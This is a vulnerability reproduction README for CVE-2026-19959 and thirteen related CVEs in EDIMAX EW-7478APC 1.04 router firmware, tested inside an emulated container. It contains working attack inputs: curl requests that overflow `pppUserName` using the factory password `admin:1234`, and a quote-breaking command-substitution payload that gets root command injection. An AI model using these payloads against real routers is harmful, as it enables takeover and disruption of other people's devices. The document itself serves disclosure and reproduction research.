# CVE-2026-19959 — EDIMAX EW-7478APC v1.04

**Stack buffer overflow** in the vendor `webs` daemon: a long `pppUserName`
to `/goform/formWanTcpipSetup` overwrites the saved return address with
attacker-chosen bytes.

Full analysis: [`report/CVE-2026-19959.md`](report/CVE-2026-19959.md)

| | |
|---|---|
| Endpoint | `POST /goform/formWanTcpipSetup` |
| Parameter | `pppUserName` |
| ≤ 800 bytes | HTTP 200, daemon survives |
| ≥ 1000 bytes | SIGSEGV, `si_addr` = your bytes (`A`→`0x41414140`, `B`→`0x42424242`) |
| Auth | **required** — no header gives 401, handler never entered |

That `si_addr` tracks the payload byte for byte is the proof of *control*; a
plain crash would only prove SIGSEGV.

**This is a crash with proven control, not a shell.** No working exploit was
built — see the limits below.

A separate, also-real finding lives in
[`report/stainfo-formAccept-injection.md`](report/stainfo-formAccept-injection.md):
command injection as root via `/goform/stainfo` and `/goform/formAccept`.
That is **not** this CVE; my first pass mislabelled it — see report §5.

## Quick start

```bash
sha256sum -c yixuan-edimax-ew7478apc-104.tar.sha256
docker load -i yixuan-edimax-ew7478apc-104.tar

docker run -itd --privileged --name ew7478 -p 127.0.0.1:8090:80 \
       yixuan/edimax-ew7478apc:1.04
docker logs -f ew7478          # wait for "webs listening on :80"
```

```bash
python3 CVE-2026-19959.py --target 127.0.0.1:8090 --readback
```

```
  control  daemon alive before                yes                        yes                        OK
  control  pppUserName=800 (below threshold)  HTTP 200, daemon up=True   HTTP 200, daemon survives  OK
  control  daemon alive after safe request    yes                        yes                        OK
  exploit  pppUserName=5000 fill='A'          HTTP 200, daemon up=False  daemon dies                OK
REPRO_VERDICT: PASS stack overflow reaches the saved return address
```

By hand — the public PoC, plus the header it omits:

```bash
# 800 bytes: safe, proves the endpoint works and the daemon survives
curl --noproxy '*' -u admin:1234 \
     --data-urlencode "pppUserName=$(head -c 800 /dev/zero | tr '\0' A)" \
     --data 'wanMode=2&pppConnect=1' \
     http://127.0.0.1:8090/goform/formWanTcpipSetup

# 5000 bytes: kills the daemon
curl --noproxy '*' -u admin:1234 \
     --data-urlencode "pppUserName=$(head -c 5000 /dev/zero | tr '\0' A)" \
     --data 'wanMode=2&pppConnect=1' \
     http://127.0.0.1:8090/goform/formWanTcpipSetup
```

`--noproxy '*'` is mandatory on this host: a global proxy hijacks loopback.

## The circulated PoC omits the auth header

The public PoC posts without `Authorization`. Measured here, that gets
**401** and the handler is never entered — no crash, no overflow. It only
works on a stock device because `admin:1234` is the factory default and
something upstream already holds that session. An operator who changed the
admin password is not reachable through this endpoint as written.

`admin` / `1234` are in the firmware: `etc.tmp/config.bin` offsets `0x10443`
and `0x10462`. The check is `auth_check_userpass2` (`0x415e08`), doing
`apmib_get(0x35)` / `(0x36)` then two `strcmp`s.

## The sink

```asm
0x4668e0  websGetVar(conn, "pppUserName", "")
0x46690c  strchr(value, '#')                 ; no length check
0x466928  strcat(sp+0x18, value)             ; unbounded copy
```

A `#` in the value takes the other branch (`0x466948`), which truncates there
and copies a different piece — measured: still overflows either way.

## Emulation facts

| | |
|---|---|
| Web server | `bin/webs`, **Boa 0.94.14rc21**, MIPS-II **little-endian** — `qemu-mips` is the wrong interpreter |
| Web root | `/web`, `DirectoryIndex index1.asp` |
| Flash | `/dev/mtdblock3` read from offset 0 by `apmib_hwconf`, header `"HS02"`. Without it apmib fails and every request SIGSEGVs at `0x3bda` |
| `/etc` | almost empty in the SquashFS; the device copies `etc.tmp/*` at boot. Without it: `No such user: root` |
| Auth | `Auth / /etc/boa/boa.passwd`; factory credential `admin:1234` |
| `/tmp` | real directory here (not a `/var` symlink as on some Edimax models) |

The flash row is the one that will cost you an afternoon: the symptom is
"every HTTP request kills the server", which looks exactly like a broken PoC.

### Run modes

| | `--privileged` (mode A) | unprivileged (mode B) |
|---|---|---|
| `system()`'s `/bin/sh` | firmware MIPS busybox | x86 static busybox |
| `webs` itself | native MIPS | native MIPS |

Mode A registers a kernel-global binfmt entry and removes it on
`docker stop`. If you `docker rm -f`, clean up with:

```bash
docker run --rm --privileged debian:bookworm bash -c \
  'mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc && \
   echo -1 > /proc/sys/fs/binfmt_misc/qemu-mipsel'
```

## What this does not show

- **No working exploit.** Control of the saved return address is proven. A
  reliable exploit still needs the exact `$ra` offset (only the ≤800/≥1000
  threshold was measured), a return target, and bad-byte handling. **Crash
  with proven control ≠ shell.**
- **No real hardware.** Kernel, MTD and radio are simulated.
- **No fixed firmware** to compare against; 1.04 is the only release found.
- **Only `pppUserName`** of the 12 fields the PoC sends was varied.
- **The mislabelling is recorded, not hidden** — report §5 explains why my
  first pass attached this CVE to a different bug.

## Warning

Root-level memory corruption with a published default password. Bind to
loopback. Never expose this container to an untrusted network.

---

# The other 13 CVEs on the same firmware

All 13 records name this exact firmware. Full table, per-handler gate chains
and the three-pass history:
[`report/CVE-2026-suite.md`](report/CVE-2026-suite.md),
[`report/gates.md`](report/gates.md),
[`report/methodology.md`](report/methodology.md).

| CVE | endpoint | parameter | measured |
|---|---|---|---|
| CVE-2026-19963 | `/goform/stainfo` | `interface` | **RCE as root** |
| CVE-2026-13560 | `/goform/formAccept` | `submit-url` | **RCE as root** |
| CVE-2026-19962 | `/goform/setWAN` | `pppUserName` | **RCE as root** |
| CVE-2026-19960 | `/goform/formWlbasic` | `rootAPmac` | **RCE as root** |
| CVE-2026-13561 | `/goform/formiNICbasic` | `rootAPmac` | **RCE as root** |
| CVE-2026-13563 | `/goform/formL2TPSetup` | `L2TPUserName` | overflow, daemon dies |
| CVE-2026-19961 | `/goform/formWlSiteSurvey` | `selSSID` | overflow, daemon dies |
| CVE-2026-13562 | `/goform/formiNICSiteSurvey` | `selSSID` | overflow, daemon dies |
| CVE-2026-13564 | `/goform/formPPPoESetup` | `pppUserName` | overflow, daemon dies |
| CVE-2026-13582 | `/goform/formUSBAccount` | `UserName` | overflow, daemon dies |
| CVE-2026-13583 | `/goform/formUSBFolder` | `ShareName` | overflow, daemon dies |
| CVE-2026-13581 | `/goform/formStaDrvSetup` | `rootAPmac` | **not reproduced** — the sink gets a sentinel, not the request value |
| CVE-2026-13580 | `/goform/formQoS` | `selSSID` | **not reproduced** — the handler never reads `selSSID` |

The `REPRO_VERDICT` line from `evidence/CVE-2026-suite-transcript.txt` is the
authority; this table is a summary of it.

```bash
./run-capture.sh evidence      # one fresh container + one pcap per CVE
```

**Run each CVE in its own container.** `apmib_set` persists the payload into
`/dev/mtdblock3`; after one overflow row the next row tests a corrupted
device and reports `daemon was already down`, which reads as a negative result.

## Why the injection payloads look odd

`formWlbasic` / `formiNICbasic` build

```asm
sprintf(buf, "echo '%s' > /tmp/apclii0_rootMAC", value)
system(buf)
```

The value is single-quoted, and the handler NULs the string at the first `;`
before copying. So `1;hostname>/tmp/x;` is truncated and never injects, and
`1';hostname>/tmp/x;'` reaches the shell with an unterminated quote. What works
is ``'`hostname>/tmp/x`'`` — close the quote, use command substitution, no
separator needed:

```
execve("/bin/sh", {"sh","-c","echo ''`hostname>/tmp/injI`'' > /tmp/apclii0_rootMAC"})
```

Both handlers also require `doConnectTest` to be non-empty before they touch
`rootAPmac` at all. Without it they answer 200 in milliseconds and do nothing,
which is indistinguishable from a patched firmware.

## Reading a marker back

Inside the emulated chroot `/tmp` is `/fw/tmp`, so the marker written by an
injected command is at `/fw/tmp/<name>`, not `/tmp/<name>`.

```bash
docker exec <container> cat /fw/tmp/cve_19963.txt
```
